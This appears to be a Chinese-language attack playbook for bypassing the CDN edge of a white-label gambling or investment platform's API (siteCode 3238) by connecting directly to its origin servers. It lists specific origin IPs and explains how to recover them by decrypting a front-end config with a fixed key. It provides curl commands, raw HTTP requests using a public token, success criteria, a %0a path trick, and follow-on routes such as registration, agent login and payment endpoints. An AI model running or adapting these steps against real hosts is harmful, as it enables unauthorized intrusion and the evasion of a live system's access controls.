# hall BFF 源站直连暴露 → 绕过网宿 CDN 边缘（siteCode 3238）

## 1. 原理与适用面
白标资金盘 /hall/api 网关（Go BFF，siteCode 隔离，AES-CBC 请求信封）在网宿 CDN 之后，
但部分 `api_domain` 直接解析到源站 IP，公网 443 裸露。源站不过滤来源、不做边缘那套
CC/路径规则，于是形成：

  源站直连   → 业务层（200 / 74B / code 2006「参数异常」），响应头无 via
  CDN 前端   → 边缘拦截（200 / 107B / code 9110 Access Restricted），响应头带 via: 1.1 PS-SIN-…

可用于：被边缘 9110 封户、被路径级 403、被路径归一化截断的租户，改走源站 IP 继续测。

## 2. 前置条件
- 目标公网 443 可达，TLS 自签 → `curl -k`
- 无需任何登录会话；只需 `siteCode:3238` + 全平台公开 staticToken
  （匿名 `GET /hall/api/gohal/getSysInfo?os_type=4` 的 `data.token`）
- 本机若挂 HTTP 代理，必须 `--noproxy '*'` / `requests(trust_env=False)`，否则代理按 Host 分流会造出假 200

## 3. 源站 IP 的来源（可复现，不靠猜）
任一同族前端主机：
```bash
curl -sk --noproxy '*' https://<FRONTEND_HOST>/cocos/config_data.json -o config.enc
# base64 密文，AES-128-ECB 固定密钥解密（见同族条目 kb:wg-lobby-cocos-config-data-oss-bucket-unauth-aes-ecb-infra-l）
# 解开后按 siteCode 找 api_domain 数组
```
本租户 3238 的 api_domain 数组里明文列出：
- https://153.43.170.88
- https://153.43.170.59
- https://153.43.230.177   ← 经网宿，用于差分对照

## 4. 三步复现

### 4.1 定性：是不是源站
```bash
curl -sk -D - --noproxy '*' -H "User-Agent: $UA" https://153.43.170.88/
```
判据：响应头只有 `server: nginx`，没有 `via` / `x-tag` / `ws-action`
（CDN 前端每条响应都带 `via: 1.1 PS-SIN-...`）。
根路径体为 openresty 404/552B 属正常。

### 4.2 直连打进业务层
```http
POST /hall/api/member/user/info HTTP/1.1
Host: 153.43.170.88
Content-Type: application/json
siteCode: 3238
currency: CNY
x-version: 9
x-data-mode: plain
token: <STATIC_TOKEN>
Content-Length: 2

{}
```
判据：`HTTP 200` / 74B
```json
{"errorCode":41032006,"code":2006,"msg":"参数异常","time":1794171094}
```
且响应头无 Via。同簇 153.43.170.59 同路径同请求应逐字节同构。

### 4.3 差分对照：证明拦在边缘
同一请求改打网宿前端：
```http
POST /hall/api/member/user/info HTTP/1.1
Host: 153.43.230.177
（其余头与 body 完全相同）
```
判据：`HTTP 200` / 107B
```json
{"err_code":41009110,"code":9110,"msg":"Access Restricted(error: 37109187a8dd8dbc)"}
```
响应头 `via: 1.1 PS-SIN-047qh52:13 (W)`。
一放一拦 → 可复现的边缘绕过。

### 4.4 裸网关指纹（辅助确认同一栈）
- `GET /hall/api` → 200 / 125B `{"err_code":41000,...,"msg":"Failed to obtain server..."}`
- `GET /hall/api` + `siteCode` 头 → 200 / 145B `{"err_code":410099,"msg":"The current device has been logged out"}`

## 5. 判定表
| 现象 | 含义 |
|---|---|
| 200 + 74B + code 2006，无 via | 已直连源站并进入业务层（成功） |
| 200 + 107B + code 9110，带 via | 走的是 CDN 边缘，绕过未生效 |
| 只有 nginx 404/552B（根路径） | 主机可达，路径不对 |
| 代理页/异常 200 | 本机代理污染，去 `--noproxy '*'` 重测 |

## 6. 常见失败原因
1. **挂系统代理** → 假 200/假 403，必须 `--noproxy '*'`。
2. **用域名而不是 IP**，且该域名仍解析到 CDN → 回 9110，误以为"没绕过"。
3. **误读 9110**：9110 是边缘/网关封户，不是接口不存在；下一步应换源站直连，
   或对 CDN 侧用 `%0a` 尾部路径（kb:wg-lobby-9110-gateway-block-not-cover-member-agent-login-lf）。
4. **头不全**：缺 `x-version` / `x-data-mode` 时源码站也可能被业务层挡；
   回 2006 才是"进层"证据，连不上/纯 404 说明没打通。
5. **限速**：保持 ≤2 req/s，避免触发源站自身限速后误判为被封。

## 7. 后续利用面
拿到这条信道后，把此前被边缘规则压制的路由（member/register、member/agent/login、
finance/payTypeV4、finance/pay/NOPayList 等）改走源站 IP 重测，
绕过的是"边缘 CC 校验 + 路径级封禁 + 路径归一化"三层，不是源站业务鉴权。